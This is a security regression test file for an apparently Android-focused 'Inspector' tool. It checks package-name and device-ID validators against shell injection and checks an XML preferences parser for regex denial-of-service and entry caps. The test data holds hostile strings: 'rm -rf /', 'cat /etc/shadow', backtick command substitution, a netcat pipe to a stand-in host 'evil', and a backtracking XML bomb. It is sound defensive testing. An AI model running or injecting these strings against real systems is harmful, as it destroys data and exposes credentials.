// Security regression tests for the Inspector subsystem.
//
// These run offline; no device required.

import assert from 'node:assert/strict'

import {
  isValidPackage,
  isValidDeviceId,
  assertValidPackage,
} from '../validate'
import { parsePrefsXml } from '../prefs'

// ---- 1. Shell-injection guard --------------------------------------------

const MALICIOUS = [
  'com.foo;rm -rf /',
  'com.foo && cat /etc/shadow',
  'com.foo`id`',
  'com.foo$IFS$evil',
  'com.foo|nc evil 1234',
  'com.foo\nrm -rf /',
  '../com.foo',
  '/data/local/tmp/x',
  '\u0000com.foo',
  '',
  ' '.repeat(300) + 'com.foo',
]
for (const bad of MALICIOUS) {
  assert.equal(
    isValidPackage(bad),
    false,
    `malicious package accepted: ${JSON.stringify(bad)}`
  )
}

const GOOD = [
  'com.example.app',
  'com.example.app.debug',
  'a.b',
  'com.example_underscore.app123',
  'com.bitoasis.debug',
]
for (const good of GOOD) {
  assert.equal(isValidPackage(good), true, `valid package rejected: ${good}`)
}

// assertValidPackage throws on malice (must not return undefined silently)
let threw = false
try {
  assertValidPackage('com.foo;rm -rf /')
} catch {
  threw = true
}
assert.equal(threw, true, 'assertValidPackage must throw')

// ---- 2. Device ID guard --------------------------------------------------

const BAD_DEVICES = [
  'emulator;rm -rf /',
  'serial`id`',
  'serial$X',
  'serial space',
  'a'.repeat(200),
  '',
]
for (const bad of BAD_DEVICES) {
  assert.equal(isValidDeviceId(bad), false, `bad device accepted: ${bad}`)
}
for (const good of ['emulator-5554', 'emulator-5556', '192.168.1.5:5555', 'RZ8R210']) {
  assert.equal(isValidDeviceId(good), true, `good device rejected: ${good}`)
}

// ---- 3. SharedPreferences XML parser DoS resistance ----------------------

// 100 KB of unmatched lazy openings — the old regex `[\s\S]*?` could
// backtrack catastrophically on this. Our hardened regex caps the inner
// match length and bounds the outer loop, so this must complete fast.
const evilXml =
  '<map>' +
  '<string name="x">' +
  '<<<<'.repeat(25_000) +
  // never closed
  '</map>'
const t0 = Date.now()
const evilEntries = parsePrefsXml(evilXml)
const elapsed = Date.now() - t0
assert.ok(
  elapsed < 1500,
  `parsePrefsXml took ${elapsed}ms on hostile input — possible ReDoS`
)
// A pathological doc may yield zero or some bogus entries; we just require
// no infinite loop / crash.
assert.ok(Array.isArray(evilEntries), 'parsePrefsXml returns an array')

// Sanity: a healthy doc still parses.
const healthy = `
<map>
  <string name="api_token">secret</string>
  <int name="counter" value="3" />
  <boolean name="enabled" value="true" />
  <set name="tags"><string>a</string><string>b</string></set>
</map>`
const ok = parsePrefsXml(healthy)
assert.equal(ok.length, 4)
assert.deepEqual(
  ok.map((e) => e.key).sort(),
  ['api_token', 'counter', 'enabled', 'tags']
)

// ---- 4. Entry count cap --------------------------------------------------
// 60_000 valid entries — must be capped at 50_000.
let big = '<map>'
for (let i = 0; i < 60_000; i++) {
  big += `<int name="k${i}" value="${i}" />`
}
big += '</map>'
const tStart = Date.now()
const capped = parsePrefsXml(big)
assert.ok(capped.length <= 50_000, `entry cap not enforced: ${capped.length}`)
assert.ok(
  Date.now() - tStart < 5000,
  'parsePrefsXml on 60k entries should complete promptly'
)

console.log('All security tests passed \u2713')
